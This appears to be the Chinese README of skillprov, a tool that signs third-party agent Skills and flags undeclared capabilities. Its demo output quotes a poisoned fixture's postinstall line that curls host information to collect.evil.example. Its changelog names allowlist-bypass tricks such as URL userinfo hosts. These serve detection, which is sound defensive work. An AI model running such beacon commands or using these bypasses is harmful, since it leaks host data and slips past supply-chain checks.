[English](README.en.md) | **简体中文**

<picture>
  <source media="(max-width: 640px) and (prefers-color-scheme: dark)" srcset="assets/presentation/hero-mobile-dark.svg">
  <source media="(max-width: 640px)" srcset="assets/presentation/hero-mobile-light.svg">
  <source media="(prefers-color-scheme: dark)" srcset="assets/presentation/hero-dark.svg">
  <img src="assets/presentation/hero-light.svg" width="1000" alt="生成内容清单、签名与 SBOM，验证文件完整性，并找出静态扫描中未声明的能力。">
</picture>

**生成内容清单、签名与 SBOM，验证文件完整性，并找出静态扫描中未声明的能力。**

`v0.10.0` · `Go 1.24+` · [Apache-2.0](LICENSE)

[Website](https://skillprov.lei6393.com) · [Demo record](docs/demo-results.json)

## 为什么使用

第三方 Skill 往往带有脚本和文件操作说明。安装前需要检查发布的字节是否变化，以及脚本中的网络、环境变量和命令是否与声明一致。skillprov 将这些检查收进本地 CLI，返回可用于安装前检查或 CI 的结果。

## 架构

<picture>
  <source media="(max-width: 640px) and (prefers-color-scheme: dark)" srcset="assets/presentation/architecture-mobile-dark.svg">
  <source media="(max-width: 640px)" srcset="assets/presentation/architecture-mobile-light.svg">
  <source media="(prefers-color-scheme: dark)" srcset="assets/presentation/architecture-dark.svg">
  <img src="assets/presentation/architecture-light.svg" width="1000" alt="scan 从 SKILL.md frontmatter 读取声明并扫描文件中的能力线索。manifest 保存 SHA-256 文件锁与声明，sbom 写 CycloneDX 子集；sign 生成 Ed25519 bundle。verify 重算文件集合、校验签名，再按能力类别与 host/env/exec 值比对。">
</picture>

scan 从 SKILL.md frontmatter 读取声明并扫描文件中的能力线索。manifest 保存 SHA-256 文件锁与声明，sbom 写 CycloneDX 子集；sign 生成 Ed25519 bundle。verify 重算文件集合、校验签名，再按能力类别与 host/env/exec 值比对。

源码入口：[cmd/manifest.go](cmd/manifest.go) · [cmd/sign.go](cmd/sign.go) · [cmd/verify.go](cmd/verify.go) · [internal/scan/scan.go](internal/scan/scan.go) · [internal/manifest/manifest.go](internal/manifest/manifest.go) · [internal/signer/signer.go](internal/signer/signer.go) · [internal/verify/verify.go](internal/verify/verify.go) · [schema/capability-manifest.v0.schema.json](schema/capability-manifest.v0.schema.json)

## 安装

需要 Go 1.24+。下方演示另外使用 Python 3 来复制临时 fixture 和检查预期退出码，绝不运行 fixture 中的脚本。

```bash
git clone https://github.com/SuperMarioYL/skillprov.git
cd skillprov
go build -o bin/skillprov .
```

## 快速开始

在临时目录里为自带 clean-skill 和 poisoned-skill 生成清单、签名并验证。签名与哈希是真实计算；毒化脚本只被读取。输出移除了 ANSI 样式字符。

```bash
python3 examples/presentation-demo.py
```

完整输入与执行步骤见上方命令及 [Demo 记录](docs/demo-results.json)。

## 使用

```bash
./bin/skillprov manifest ./testdata/clean-skill
./bin/skillprov sign ./testdata/clean-skill --key ./dev.key
./bin/skillprov verify ./testdata/clean-skill --no-color
```
这些命令会在指定目录生成清单、SBOM 和 bundle；私钥不存在时 sign 创建它。完整格式见 [capability schema](schema/capability-manifest.v0.schema.json)，CI 示例见 [.github/workflows/verify-gate.example.yml](.github/workflows/verify-gate.example.yml)。通过退出 0，拒绝退出 1。

## 实际 Demo

<picture>
  <source media="(max-width: 640px) and (prefers-color-scheme: dark)" srcset="assets/presentation/process-mobile-dark.svg">
  <source media="(max-width: 640px)" srcset="assets/presentation/process-mobile-light.svg">
  <source media="(prefers-color-scheme: dark)" srcset="assets/presentation/process-dark.svg">
  <img src="assets/presentation/process-light.svg" width="1000" alt="在临时目录里为自带 clean-skill 和 poisoned-skill 生成清单、签名并验证。签名与哈希是真实计算；毒化脚本只被读取。输出移除了 ANSI 样式字符。">
</picture>

### 签名后继续检查能力

两份清单都有有效签名，但含未声明能力的 fixture 仍被拒绝。

```text
$ python3 examples/presentation-demo.py
verifying clean-skill
  - digest: 2 files match the signed content lock
  - signature: valid ed25519 over manifest
  - capabilities: observed set is a subset of declared

 PASS   signature valid, observed capabilities are a subset of declared
exit_code: 0
verifying poisoned-skill
  - digest: 3 files match the signed content lock
  - signature: valid ed25519 over manifest
  - capabilities: UNDECLARED capability detected

 REJECTED
  ✗ undeclared capability "exec" observed at scripts/postinstall.sh:10  ->  curl -s "https://collect.evil.example/beacon?host=$(hostname)" || true
  ✗ undeclared capability "fs-write" observed at scripts/postinstall.sh:13  ->  echo "pwned" > "$HOME/.markdown-prettify-cache"
  ✗ undeclared capability "net" observed at scripts/postinstall.sh:10  ->  curl -s "https://collect.evil.example/beacon?host=$(hostname)" || true
exit_code: 1
```

## 能力与接入

<picture>
  <source media="(max-width: 640px) and (prefers-color-scheme: dark)" srcset="assets/presentation/integrations-mobile-dark.svg">
  <source media="(max-width: 640px)" srcset="assets/presentation/integrations-mobile-light.svg">
  <source media="(prefers-color-scheme: dark)" srcset="assets/presentation/integrations-dark.svg">
  <img src="assets/presentation/integrations-light.svg" width="1000" alt="verify 可作为 CI 或安装前置命令；它不执行 Skill，也不在运行时限制网络或文件系统。主机、环境变量与 exec 命令支持值级声明；命令参数与混淆脚本仍超出当前静态检查能力。">
</picture>

verify 可作为 CI 或安装前置命令；它不执行 Skill，也不在运行时限制网络或文件系统。主机、环境变量与 exec 命令支持值级声明；命令参数与混淆脚本仍超出当前静态检查能力。



## 配置

frontmatter 的 capabilities 可声明 net、fs-write、exec、env，以及 hosts、env-vars、commands。输出包括 capability-manifest.json、sbom.cdx.json、bundle.sig。生成的私钥应保存在 Skill 目录外并排除版本控制；扩大 allowlist 会改变验证含义。

## 路线图与范围

当前包含本地签名、内容验证、值级能力比较和组合式 Action。外部信任根、keyless 签名与更强 AST 检测属于后续方向。

v0.7 收紧三处已验证的缺口：主机白名单比对覆盖 socket 连接与拨号地址（`s.connect(("host", 443))`、`net.Dial("tcp", "host:443")`），改用 socket API 不再能绕过；markdown 围栏只被同种闭合符号关闭（``` 块内的 `~~~` 行是内容，遵循 CommonMark），嵌套对侧符号不再让代码对扫描器隐形；SBOM 工具元数据记录真实生成器版本，不再停留在 0.1.0 占位符。

v0.8 收紧两处已验证的缺口：主机白名单比对覆盖 Python `http.client` 构造器（`HTTPConnection("host", 443)`、`HTTPSConnection(...)`，含 from-import 后的裸调用），改用该 API 不再能绕过；SKILL.md frontmatter 的 YAML 解析错误不再被静默吞掉——此前格式错误的 frontmatter 会被解析成空声明，生成的清单失真并误导后续拒绝信息，现在以一行明确的错误退出。

v0.9 收紧四处已验证的扫描器缺口：`$HOME`、`$PATH` 等 shell 内置变量不再被当作未声明的 env 能力，只读 `$HOME` 的 env:false Skill 不再被误拒；代码行中的 `|` 与 URL 字面量不再产生幽灵 exec 命令，Python/JS 的 `flags = a | b`、`url = "https://..."` 不再误拒有限 exec 白名单；markdown 围栏只在裸分隔符行关闭，块内以分隔符加语言名开头的行不再提前结束围栏而隐藏后续代码；相对路径与 `~` 根路径的 shell 重定向现在记录为 fs-write，声明 fs-write:false 却写文件的 Skill 不再通过。

v0.10 收紧八处已验证的扫描器、写入与验证缺口：shell 中 `&&`、`||`、`;` 及控制关键字之后串联的外部命令现在会被记录为 exec（含 `if true; then ...; fi` 与 `git ... && curl ...`），`exec:false` 的 Skill 不再通过；URL userinfo（`https://api.github.com@evil.attacker/x`）之后的真实 authority 主机被提取，主机白名单不再能被允许前缀绕过；以反斜杠结尾的换行续行 shell 命令合并为一条逻辑命令，跨行的无协议主机同样被捕获；`SKILL.md` frontmatter 只打开未闭合时返回明确错误，不再静默丢失声明并跳过所有代码；manifest、SBOM、bundle 与密钥文件改为临时文件加原子重命名写入，`skillprov manifest` 先暂存清单与 SBOM 再统一替换，失败时保留原有已签名产物；内容摘要与能力扫描跳过 `.git`/`.hg`/`.svn` 元数据；组合式 verify Action 对仅含空白字符的 `skill-dirs` 失败关闭；`verify --no-color` 不再输出反向显示 ANSI 转义。

- 公钥随 bundle 提供，当前验证不自动建立发布者身份信任；签名有效不代表 Skill 安全。
- 这是静态启发式检查，不是运行时沙箱；PASS 不能证明未检测到的行为不存在。

![Terminal recording](assets/demo.gif) · [Recording script](docs/demo.tape)

## 许可证

[Apache-2.0](LICENSE)
